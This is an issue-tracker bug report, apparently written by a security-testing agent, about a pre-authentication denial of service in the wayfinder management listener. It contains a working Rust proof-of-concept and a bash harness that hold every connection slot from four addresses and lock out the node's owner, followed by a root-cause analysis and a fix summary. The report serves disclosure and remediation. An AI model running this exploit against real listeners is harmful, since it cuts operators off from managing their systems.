---
# wf-ntq6
title: 'fix(server): four source addresses hold every pre-auth slot, locking out even the node''s own key'
status: completed
type: bug
priority: critical
tags:
    - found-by::pentest
    - agent::security
created_at: 2027-01-02T12:54:39Z
updated_at: 2027-01-02T16:51:59Z
---

🤖 **penetration-tester**: surface 2 (the provider's management listener), as an outsider with no credential. A way around completed **wf-k3lp**'s fix: that bean's summary says several machines together can still fill the cap. This shows one machine with four addresses does it, for as long as it likes, and that the way back the docs promise (the node's own seed, at the self-key tier) is locked out too.

**Attacker:** anyone who can open TCP connections to the management port from four source addresses. Nothing else: no certificate, no account, no enrollment token; any made-up Ed25519 key completes the handshake. On the deployed CA the port is `0.0.0.0:7700` (`nix/machines/wayfinder-ca/common.nix:210`) and open to `0.0.0.0/0` (`infra/oracle/variables.tf:48`), so four IPv4 addresses anywhere will do. That is why this is `critical` under the penetration-tester's rule that a finding is critical when its PoC would work against a surface the deployed CA exposes. On its own merits it is an unbounded denial of service of the management API (`normal`, arguably `high`). The PoC was not run against the deployed CA; see Limits.

**Impact:** while the attacker holds 64 connections, every new connection to the listener is dropped before the TLS handshake, whoever makes it. In the run below the node's owner, holding the node's own identity seed, was refused 5 times out of 5 over 150 s, and got in at once when the attacker stopped. On a provider that means, for the whole attack: no operator or admin reaches the management API (the self-key path the root `CLAUDE.md` names as the way back from a stranded mesh included); the dashboard on the same host cannot sign anyone in or open a session connection, since it connects from `127.0.0.1` like everyone else (`common.nix:190`); no node enrolls over `SubmitCsr`; no member gets a VPN credential. The node keeps routing, and renewal over the mesh (design 24) does not use this listener. The cost to the attacker is 64 idle TLS connections and one small request per connection every 30 s, about two frames a second in total. The slots fill in about a second (each source gets a 20-connection burst).

**Proof of concept:** run against `04803c72` on Linux (the extra loopback addresses `127.0.0.2`–`127.0.0.5` exist on `lo` by default), against a real `wayfinder-tap` started from the checkout with a management listener and no links. Save the attacker as `libs/wayfinder-client/tests/pentest_poc_scratch.rs`:

```rust
//! Pentest PoC (scratch, not for commit): hold all 64 uncredentialed slots
//! of a running node's management listener from 4 loopback addresses.
#![allow(clippy::unwrap_used, clippy::expect_used)]

use std::sync::Arc;
use std::time::Duration;

use futures::SinkExt;
use futures::StreamExt;
use prost::Message;
use rustls::DigitallySignedStruct;
use rustls::SignatureScheme;
use rustls::client::AlwaysResolvesClientRawPublicKeys;
use rustls::client::danger::{HandshakeSignatureValid, ServerCertVerified, ServerCertVerifier};
use rustls::crypto::{WebPkiSupportedAlgorithms, ring};
use rustls::pki_types::{CertificateDer, ServerName, UnixTime};
use tokio_util::codec::LengthDelimitedCodec;
use wayfinder_protos::wayfinder::v1alpha::wayfinder_request::Request;
use wayfinder_protos::wayfinder::v1alpha::{
    AuthenticateRequest, GetTrustAnchorRequest, WayfinderRequest, WayfinderResponse,
};

#[derive(Debug)]
struct AnyKey(WebPkiSupportedAlgorithms);
impl ServerCertVerifier for AnyKey {
    fn verify_server_cert(
        &self,
        _: &CertificateDer<'_>,
        _: &[CertificateDer<'_>],
        _: &ServerName<'_>,
        _: &[u8],
        _: UnixTime,
    ) -> Result<ServerCertVerified, rustls::Error> {
        Ok(ServerCertVerified::assertion())
    }
    fn verify_tls12_signature(
        &self,
        _: &[u8],
        _: &CertificateDer<'_>,
        _: &DigitallySignedStruct,
    ) -> Result<HandshakeSignatureValid, rustls::Error> {
        Err(rustls::Error::General("tls1.2".into()))
    }
    fn verify_tls13_signature(
        &self,
        m: &[u8],
        c: &CertificateDer<'_>,
        d: &DigitallySignedStruct,
    ) -> Result<HandshakeSignatureValid, rustls::Error> {
        wayfinder_tls_mgmt::verify_raw_key_signature(m, c, d, &self.0)
    }
    fn supported_verify_schemes(&self) -> Vec<SignatureScheme> {
        self.0.supported_schemes()
    }
    fn requires_raw_public_keys(&self) -> bool {
        true
    }
}

fn enc(r: Request) -> bytes::Bytes {
    WayfinderRequest { request: Some(r) }.encode_to_vec().into()
}

#[tokio::test(flavor = "multi_thread")]
async fn hold_every_uncredentialed_slot() {
    let target: std::net::SocketAddr = std::env::var("TARGET").unwrap().parse().unwrap();
    let hold = Duration::from_secs(std::env::var("HOLD_SECS").unwrap().parse().unwrap());
    let provider = Arc::new(ring::default_provider());
    // A throwaway key: the attacker holds no credential of any kind.
    let key = wayfinder_tls_mgmt::certified_key_from_seed(&[0x41; 32]).unwrap();
    let cfg = rustls::ClientConfig::builder_with_provider(provider.clone())
        .with_protocol_versions(&[&rustls::version::TLS13])
        .unwrap()
        .dangerous()
        .with_custom_certificate_verifier(Arc::new(AnyKey(provider.signature_verification_algorithms)))
        .with_client_cert_resolver(Arc::new(AlwaysResolvesClientRawPublicKeys::new(key)));
    let connector = tokio_rustls::TlsConnector::from(Arc::new(cfg));

    let mut tasks = Vec::new();
    for src in 2u8..=5 {
        for _ in 0..16 {
            let connector = connector.clone();
            tasks.push(tokio::spawn(async move {
                let sock = tokio::net::TcpSocket::new_v4().unwrap();
                sock.bind((std::net::Ipv4Addr::new(127, 0, 0, src), 0).into()).unwrap();
                let tcp = sock.connect(target).await.ok()?;
                let tls = connector
                    .connect(ServerName::try_from("x").unwrap(), tcp)
                    .await
                    .ok()?;
                let mut f = LengthDelimitedCodec::builder().new_framed(tls);
                f.send(enc(Request::Authenticate(AuthenticateRequest { cert: vec![] })))
                    .await
                    .ok()?;
                f.next().await?.ok()?;
                let start = std::time::Instant::now();
                let mut kept = 0u32;
                while start.elapsed() < hold {
                    // Under UNCREDENTIALED_IDLE_TIMEOUT (60 s): one request every 30 s.
                    tokio::time::sleep(Duration::from_secs(30).min(hold.saturating_sub(start.elapsed()))).await;
                    if start.elapsed() >= hold {
                        break;
                    }
                    f.send(enc(Request::GetTrustAnchor(GetTrustAnchorRequest {})))
                        .await
                        .ok()?;
                    let r = WayfinderResponse::decode(f.next().await?.ok()?).ok()?;
                    let _ = r;
                    kept += 1;
                }
                Some(kept)
            }));
            // Stay under the per-source connection bucket (20 burst, 2/s).
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
    }
    let mut held = 0;
    for t in tasks {
        if let Ok(Some(_)) = t.await {
            held += 1;
        }
    }
    println!("attacker: {held}/64 connections held open for {hold:?}");
}
```

Then save this as `poc.sh` in the repo root and run `bash poc.sh` (about three minutes):

```bash
#!/usr/bin/env bash
# Run from the repo root after saving the test file. Linux (needs 127.0.0.2-5 on lo).
set -u
cargo build -q -p wayfinder-tap -p wayfinder-ctl
cargo nextest run -p wayfinder-client --test pentest_poc_scratch --no-run >/dev/null 2>&1
D=$(mktemp -d)
cat > "$D/node.yml" <<YML
server:
  type: Tls
  addr: 127.0.0.1:17741
  identity_seed_path: $D/identity.seed
runtime_state_path: $D/state.json
require_time_sync: false
links: []
YML
./target/debug/wayfinder-tap --config "$D/node.yml" > "$D/tap.log" 2>&1 &
TAP=$!
sleep 3
CTL="./target/debug/wayfinder-ctl --connect 127.0.0.1:17741 --identity $D/identity.seed"
echo "== before the attack, the owner with the node's own seed:"; timeout 20 $CTL node-info 2>&1 | head -1
TARGET=127.0.0.1:17741 HOLD_SECS=150 timeout 200 \
  cargo nextest run -p wayfinder-client --test pentest_poc_scratch --no-capture > "$D/attack.log" 2>&1 &
ATK=$!
sleep 8
for t in 10 40 70 100 130; do
  echo "== about ${t}s into the attack:"; timeout 20 $CTL node-info 2>&1 | head -1; sleep 25
done
wait $ATK; grep -E "attacker:|PASS|FAIL" "$D/attack.log"
echo "== after the attack:"; timeout 20 $CTL node-info 2>&1 | head -1
echo "== node refusals logged: $(grep -c 'refused by the pre-authentication limits' "$D/tap.log")"
kill $TAP
```

Output:

```
== before the attack, the owner with the node's own seed:
node 46:ad:cb:b1:fb:43
== about 10s into the attack:
Error: TLS handshake with the management API
== about 40s into the attack:
Error: TLS handshake with the management API
== about 70s into the attack:
Error: TLS handshake with the management API
== about 100s into the attack:
Error: TLS handshake with the management API
== about 130s into the attack:
Error: TLS handshake with the management API
attacker: 64/64 connections held open for 150s
        PASS [ 151.380s] (1/1) wayfinder-client::pentest_poc_scratch hold_every_uncredentialed_slot
== after the attack:
node 46:ad:cb:b1:fb:43
== node refusals logged: 5
```

An earlier run of the same attack, with the same commands inline, gave the same result (5/5 refused, 64/64 held).

**Why it works:**

- The accept loop takes an uncredentialed slot for every connection before the handshake, and drops the socket when none is free (`libs/wayfinder-server/src/transport.rs:1905-1911`, `admit` at `:513-525`). Nobody can be told apart at that point, so the owner's connection needs a free slot exactly as a stranger's does. It gives the slot back only once it has proved a credential (`credentialed`, `:619`).
- There are 64 slots (`:411`) and one source may hold 16 (`:421`), so four sources hold them all. Each source's connection bucket starts at 20 (`:258`), so each fills its share at once.
- An enrollment-tier connection keeps its slot for as long as it sends a request at least every 60 s (`UNCREDENTIALED_IDLE_TIMEOUT`, `:443`, applied at `:1150-1152`). `GetTrustAnchor` is on that tier and unmetered (`libs/wayfinder-protos/src/rpc.rs:447-451`), so keeping a slot costs one cheap request every 30 s.
- Every limit is keyed on the full source `IpAddr`, so four addresses are four independent shares.

**Limits:**

- Not run against the deployed CA or over a real network; only on loopback, against a plain node rather than one in provider mode. The listener and its limits are the same code either way (`serve_tls_server` and `serve_tls_server_with_vpn` share the accept loop).
- IPv6 not tried. The deployed listener is IPv4-only. A listener on `[::]` would let one host with an ordinary /64 do this from a single machine, since each address is its own share.
- Not measured: whether an admin connection that was already open before the attack keeps working. By the code it should, since it gave its slot back, but the dashboard opens a fresh provider connection per sign-in, so a running dashboard session is not enough to rescue the operator.
- Each refused connection logs a `warn!` (`transport.rs:1906`), which a peer reconnecting in a loop can repeat; capped here by the connection bucket, so not pursued.

**Owner:** security-engineer (`agent::security`): the pre-authentication limits in `libs/wayfinder-server/src/transport.rs` are its lane, and it fixed wf-k3lp. Two directions, for the owner to judge. Decide who gets a slot after the handshake, not before it: by then the server knows the client's raw key, so the node's own key (and a key with a live admin session) can be let through even when strangers hold every slot. Or make a full cap evict the longest-held enrollment-tier connection instead of refusing the newcomer, so holding slots stops being free. A larger cap or a smaller per-source share only changes how many addresses the attack needs.

## Summary of Changes

A full pre-authentication cap now evicts its oldest uncredentialed connection instead of refusing the newcomer (`Slots::take` in `libs/wayfinder-server/src/transport.rs`). The accept loop every TLS management listener runs (`serve_tls_server`, and `serve_tls_server_with_vpn` through it) races each connection against `PreAuthGuard::evicted`, so an evicted one closes. A connection that proves a management credential has already given its slot back and can never be evicted. Four sources holding every slot therefore no longer lock anyone out: a newcomer keeps its slot until 64 newer connections arrive. Churning connects is still an attack on remote clients: a slot survives about `64 / (2·N)` s under churn from N sources, so about 64 IPv4 addresses keep out a client that needs ~0.3 s from accept to `Authenticate` (remote management, `SubmitCsr`, VPN enrollment). An on-host client survived 250 sources. That residual is wf-k4rx. The per-source share and connection rate limit are unchanged.

Test: `strangers_holding_every_slot_do_not_lock_out_the_owner` runs the PoC over the real listener (four loopback sources hold all 64 slots at the enrollment tier, then the node's own key authenticates), and it failed before the fix. It also checks that the evicted stranger's connection is closed and that a newer one stays open.
